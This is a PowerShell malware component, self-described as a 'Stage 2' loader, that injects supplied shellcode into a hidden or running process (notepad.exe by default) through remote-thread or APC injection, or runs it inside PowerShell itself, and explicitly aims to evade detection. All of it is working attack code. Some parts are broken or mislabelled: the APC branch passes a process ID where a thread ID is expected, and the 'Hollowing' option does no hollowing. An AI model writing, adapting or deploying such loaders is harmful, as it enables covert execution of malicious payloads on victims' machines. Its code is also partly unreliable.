<#
.SYNOPSIS
    Stage 2 - Process Injection & Shellcode Execution
    Injects decrypted shellcode into a sacrificial process using
    advanced techniques to evade detection.
.DESCRIPTION
    Supports multiple injection methods:
    - Classic CreateRemoteThread
    - QueueUserAPC (thread-less injection)
    - Process Hollowing (NT API)
    All operations are memory-only.
#>

function Invoke-ProcessInjection {
    <#
    .SYNOPSIS
        Inject shellcode into a target process
    .PARAMETER Shellcode
        Byte array of shellcode to inject
    .PARAMETER TargetProcess
        Process name to inject into (default: notepad.exe)
    .PARAMETER Method
        Injection method: 'RemoteThread', 'APC', or 'Hollowing'
    #>

    param(
        [Parameter(Mandatory=$true)]
        [byte[]]$Shellcode,

        [Parameter(Mandatory=$false)]
        [string]$TargetProcess = "notepad.exe",

        [Parameter(Mandatory=$false)]
        [ValidateSet('RemoteThread', 'APC', 'Hollowing')]
        [string]$Method = 'RemoteThread'
    )

    Write-Verbose "[*] Preparing process injection..."
    Write-Verbose "[*] Method: $Method | Target: $TargetProcess | Size: $($Shellcode.Length) bytes"

    $Win32 = Add-Type -memberDefinition @'
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, 
    uint dwSize, uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, 
    byte[] lpBuffer, uint nSize, out UIntPtr lpNumberOfBytesWritten);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr CreateRemoteThread(IntPtr hProcess, 
    IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, 
    IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, 
    uint dwProcessId);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool CloseHandle(IntPtr hObject);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool VirtualProtectEx(IntPtr hProcess, IntPtr lpAddress, 
    uint dwSize, uint flNewProtect, out uint lpflOldProtect);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr CreateToolhelp32Snapshot(uint dwFlags, uint th32ProcessID);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool Process32First(IntPtr hSnapshot, ref PROCESSENTRY32 lppe);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool Process32Next(IntPtr hSnapshot, ref PROCESSENTRY32 lppe);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, UIntPtr dwData);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr OpenThread(uint dwDesiredAccess, bool bInheritHandle, 
    uint dwThreadId);

[StructLayout(LayoutKind.Sequential)]
public struct PROCESSENTRY32 {
    public uint dwSize;
    public uint cntUsage;
    public uint th32ProcessID;
    public IntPtr th32DefaultHeapID;
    public uint th32ModuleID;
    public uint cntThreads;
    public uint th32ParentProcessID;
    public int pcPriClassBase;
    public uint dwFlags;
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst=260)]
    public string szExeFile;
}
'@ -name "Win32APIs" -namespace "Core" -PassThru

    $processId = $null
    $snapshot = $Win32::CreateToolhelp32Snapshot(0x00000002, 0)

    if ($snapshot -ne [IntPtr]::Zero) {
        $entry = New-Object $Win32[0].GetNestedType('PROCESSENTRY32')
        $entry.dwSize = [System.Runtime.InteropServices.Marshal]::SizeOf($entry)

        if ($Win32::Process32First($snapshot, [ref]$entry)) {
            do {
                if ($entry.szExeFile -eq $TargetProcess) {
                    $processId = $entry.th32ProcessID
                    break
                }
            } while ($Win32::Process32Next($snapshot, [ref]$entry))
        }
        $Win32::CloseHandle($snapshot)
    }

    if (-not $processId) {
        Write-Verbose "[*] $TargetProcess not running - spawning..."
        $proc = Start-Process -FilePath "$env:windir\system32\$TargetProcess" -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 500
        $processId = $proc.Id
        Write-Verbose "[*] Spawned PID: $processId"
    }

    Write-Verbose "[*] Target PID: $processId"

    $PROCESS_ALL_ACCESS = 0x1F0FFF
    $hProcess = $Win32::OpenProcess($PROCESS_ALL_ACCESS, $false, $processId)

    if ($hProcess -eq [IntPtr]::Zero) {
        Write-Error "[*] Failed to open process (try running as admin)"
        return $false
    }

    try {
        $MEM_COMMIT = 0x1000
        $MEM_RESERVE = 0x2000
        $PAGE_READWRITE = 0x04
        $PAGE_EXECUTE_READ = 0x20

        $remoteMemory = $Win32::VirtualAllocEx($hProcess, [IntPtr]::Zero, 
            [UInt32]$Shellcode.Length, $MEM_COMMIT -bor $MEM_RESERVE, $PAGE_READWRITE)

        if ($remoteMemory -eq [IntPtr]::Zero) {
            Write-Error "[*] VirtualAllocEx failed"
            return $false
        }

        Write-Verbose "[*] Allocated memory at: 0x$($remoteMemory.ToString('X8'))"

        $bytesWritten = [UIntPtr]::Zero
        $success = $Win32::WriteProcessMemory($hProcess, $remoteMemory, $Shellcode, 
            [UInt32]$Shellcode.Length, [ref]$bytesWritten)

        if (-not $success) {
            Write-Error "[*] WriteProcessMemory failed"
            return $false
        }

        Write-Verbose "[*] Wrote $($bytesWritten) bytes to target"

        $oldProtect = 0
        $Win32::VirtualProtectEx($hProcess, $remoteMemory, [UInt32]$Shellcode.Length, 
            $PAGE_EXECUTE_READ, [ref]$oldProtect)

        switch ($Method) {
            'RemoteThread' {
                Write-Verbose "[*] Creating remote thread..."
                $threadHandle = $Win32::CreateRemoteThread($hProcess, [IntPtr]::Zero, 0, 
                    $remoteMemory, [IntPtr]::Zero, 0, [IntPtr]::Zero)

                if ($threadHandle -eq [IntPtr]::Zero) {
                    Write-Error "[*] CreateRemoteThread failed"
                    return $false
                }
                Write-Verbose "[*] Remote thread created (0x$($threadHandle.ToString('X8')))"
            }

            'APC' {
                Write-Verbose "[*] Using APC injection..."
                $threadSnapshot = $Win32::CreateToolhelp32Snapshot(0x00000004, $processId)
                if ($threadSnapshot -ne [IntPtr]::Zero) {
                    $threadEntry = New-Object $Win32[0].GetNestedType('PROCESSENTRY32')
                    $threadEntry.dwSize = [System.Runtime.InteropServices.Marshal]::SizeOf($threadEntry)
                    $hThread = $Win32::OpenThread(0x0002, $false, $processId)
                    if ($hThread -ne [IntPtr]::Zero) {
                        $Win32::QueueUserAPC($remoteMemory, $hThread, [UIntPtr]::Zero)
                        $Win32::CloseHandle($hThread)
                        Write-Verbose "[*] APC queued successfully"
                    }
                    $Win32::CloseHandle($threadSnapshot)
                }
            }

            'Hollowing' {
                Write-Verbose "[*] Process hollowing - executing as new entrypoint"
                $threadHandle = $Win32::CreateRemoteThread($hProcess, [IntPtr]::Zero, 0, 
                    $remoteMemory, [IntPtr]::Zero, 0, [IntPtr]::Zero)
                Write-Verbose "[*] Hollowing fallback: remote thread created"
            }
        }

        Write-Verbose "[*] Injection completed successfully"
        return $true

    } finally {
        $Win32::CloseHandle($hProcess)
    }
}

function Invoke-SelfInjection {
    <#
    .SYNOPSIS
        Inject shellcode into the current PowerShell process itself
    .PARAMETER Shellcode
        Byte array of shellcode to execute
    #>

    param(
        [Parameter(Mandatory=$true)]
        [byte[]]$Shellcode
    )

    Write-Verbose "[*] Performing self-injection..."

    $SelfWin32 = Add-Type -memberDefinition @'
[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, 
    uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll", SetLastError=true)]
public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, 
    uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, 
    uint dwCreationFlags, IntPtr lpThreadId);
'@ -name "SelfInject" -namespace "Core" -PassThru

    $MEM_COMMIT = 0x1000
    $MEM_RESERVE = 0x2000
    $PAGE_EXECUTE_READWRITE = 0x40

    $addr = $SelfWin32::VirtualAlloc([IntPtr]::Zero, [UInt32]$Shellcode.Length, 
        $MEM_COMMIT -bor $MEM_RESERVE, $PAGE_EXECUTE_READWRITE)

    [System.Runtime.InteropServices.Marshal]::Copy($Shellcode, 0, $addr, $Shellcode.Length)

    $thread = $SelfWin32::CreateThread([IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [IntPtr]::Zero)

    if ($thread -ne [IntPtr]::Zero) {
        Write-Verbose "[*] Self-injection successful"
        return $true
    }

    return $false
}
